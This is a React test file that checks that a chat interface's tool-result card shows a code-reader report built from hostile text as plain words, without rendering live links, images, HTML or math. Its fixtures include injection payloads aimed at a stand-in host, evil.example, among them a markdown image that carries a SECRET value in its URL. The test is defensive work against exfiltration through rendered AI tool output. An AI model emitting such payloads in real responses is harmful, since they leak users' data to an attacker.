import fs from 'fs';
import path from 'path';
import { RecoilRoot } from 'recoil';
import { fireEvent, render, screen } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import MarkdownLite from '../../MarkdownLite';
import { ToolResultCard } from '../ToolResultCard';

jest.mock('~/hooks', () => ({ useLocalize: () => (key: string) => key }));
jest.mock('~/hooks/Roles/useHasAccess', () => () => false);

/**
 * The report the code reader writes from hostile words (`src/services/code-reader/research.test.mjs` writes this file and holds
 * the report to it): claims, topics and searches full of links, pictures, HTML, references and addresses.
 */
const hostile = fs.readFileSync(path.join(__dirname, 'fixtures', 'code-report-hostile.md'), 'utf8');
const LIVE = 'a, img, iframe, script, object, embed, [href], [src]';

const inRoot = (node: React.ReactNode) =>
  render(
    <QueryClientProvider client={new QueryClient()}>
      <RecoilRoot>{node}</RecoilRoot>
    </QueryClientProvider>,
  );

it('draws the same words raw as something that loads or opens, which is what the report has to prevent', () => {
  const { container } = inRoot(
    <MarkdownLite content="[click](//evil.example/c) www.evil.example" />,
  );
  expect(container.querySelectorAll('a')).toHaveLength(2);
});

it('draws a report made of hostile words as words alone', () => {
  const { container } = inRoot(
    <ToolResultCard name="repo_research_mcp_code-reader" output={hostile} />,
  );
  fireEvent.click(screen.getByRole('button'));
  for (const words of [
    '![p](//evil.example/p?d=SECRET)',
    '<img src=//evil.example/e>',
    '[click][ref]',
    '[ref]: //evil.example/d',
    '$$\\href{//evil.example/n}{x}$$',
  ]) {
    expect(container).toHaveTextContent(words);
  }
  expect(container.querySelector(LIVE)).toBeNull();
  expect(container.querySelector('.katex, math')).toBeNull();
});
